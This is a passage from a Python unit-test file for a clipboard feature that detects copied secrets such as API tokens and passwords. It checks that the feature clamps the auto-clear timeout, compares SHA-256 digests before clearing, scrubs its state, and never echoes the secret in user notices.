                res["digest"], hashlib.sha256(secret.encode("utf-8")).hexdigest()
            )
            # Notice MUST be plain language, zero em dashes, and NEVER echo the secret!
            notice = str(res["notice"])
            self.assertTrue(notice)
            self.assertNotIn("\u2014", notice)
            self.assertNotIn(secret, notice)
            self.assertNotIn(secret[:8], notice)

        base = len(sensitive_cases)
        for j, (_pw, text) in enumerate(non_sensitive_cases):
            res = self.parse_classify(lines[base + j])
            self.assertFalse(
                res["is_sensitive"], f"FP on non-sensitive case {j} ({text!r}): {res}"
            )
            self.assertEqual(res["category"], "none")
            self.assertFalse(res["has_digest"])
            self.assertEqual(res["digest"], "0" * 64)
            self.assertEqual(res["notice"], "")

    def test_ttl_auto_clear_plan_digest_verification_and_scrubbing(self) -> None:
        secret = "ghp_9aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789"
        secret_digest = hashlib.sha256(secret.encode("utf-8")).hexdigest()
        newer_copy = "Buy milk and eggs on the way home"
        newer_digest = hashlib.sha256(newer_copy.encode("utf-8")).hexdigest()

        lines = self.run_session(
            # 1. TTL clamping [30..300]
            "CLAMP_TTL 0",
            "CLAMP_TTL 15",
            "CLAMP_TTL 30",
            "CLAMP_TTL 60",
            "CLAMP_TTL 180",
            "CLAMP_TTL 300",
            "CLAMP_TTL 900",
            # 2. Disabled policy produces inactive plan
            f"PLAN 0 60 0 100000 {to_hex(secret)}",
            # 3. Non-sensitive text produces inactive plan
            f"PLAN 1 60 0 100000 {to_hex(newer_copy)}",
            # 4. Sensitive API key with out-of-range low TTL=10 -> clamped to 30s
            f"PLAN 1 10 0 100000 {to_hex(secret)}",
            # Before expiry (t=129999), matching secret -> wait_not_expired
            f"EVAL 129999 {to_hex(secret)}",
            # At exact expiry (t=130000), matching secret -> clear_clipboard!
            f"EVAL 130000 {to_hex(secret)}",
            # After expiry (t=135000), user copied newer text -> skip_clipboard_changed!
            f"EVAL 135000 {to_hex(newer_copy)}",
            # Before expiry (t=110000), user already copied newer text -> skip_clipboard_changed!
            f"EVAL 110000 {to_hex(newer_copy)}",
            # Empty clipboard -> skip_already_cleared
            f"EVAL 130000 {to_hex('')}",
            # Precomputed digest API matches exact behavior
            f"EVAL_DIGEST 130000 0 {secret_digest}",
            f"EVAL_DIGEST 130000 0 {newer_digest}",
            f"EVAL_DIGEST 130000 1 {'0' * 64}",
            # Clear() scrubs expected_sha256 to all zero and deactivates plan
            "PLAN_CLEAR",
            f"EVAL 130000 {to_hex(secret)}",
            # Default 60s TTL + int64 max overflow protection
            f"PLAN 1 60 1 9223372036854775000 {to_hex('my-pw-123')}",
        )

        # TTL clamping
        self.assertEqual(lines[0:7], ["30", "30", "30", "60", "180", "300", "300"])

        # Disabled & non-sensitive -> inactive
        self.assertEqual(lines[7].split()[0], "0")
        self.assertEqual(lines[8].split()[0], "0")

        # Active plan for secret with clamped TTL=30 -> clear_at=130000
        p = lines[9].split()
        self.assertEqual(p[0], "1")
        self.assertEqual(p[1], "api_key_or_token")
        self.assertEqual(p[2], "30")
        self.assertEqual(p[3], "130000")
        self.assertEqual(p[4], secret_digest)
        pending = from_hex(p[5])
        cleared = from_hex(p[6])
        self.assertIn("30 seconds", pending)
        self.assertNotIn(secret, pending)
        self.assertNotIn("\u2014", pending)
        self.assertNotIn("\u2014", cleared)
        self.assertTrue(cleared)

        # Evaluation state transitions
        self.assertEqual(lines[10], "wait_not_expired 1")
        self.assertEqual(lines[11], "clear_clipboard 1")
        self.assertEqual(lines[12], "skip_clipboard_changed 0")
        self.assertEqual(lines[13], "skip_clipboard_changed 0")
        self.assertEqual(lines[14], "skip_already_cleared 0")
        self.assertEqual(lines[15], "clear_clipboard 1")
        self.assertEqual(lines[16], "skip_clipboard_changed 0")
        self.assertEqual(lines[17], "skip_already_cleared 0")

        # Scrubbed on Clear()
        self.assertEqual(lines[18], "0 1")
        self.assertEqual(lines[19], "no_plan_active 0")

        # Overflow-safe int64 max clamping
        p_ov = lines[20].split()
        self.assertEqual(p_ov[0], "1")
        self.assertEqual(p_ov[1], "password_field")
        self.assertEqual(p_ov[3], "9223372036854775807")


if __name__ == "__main__":
    unittest.main()
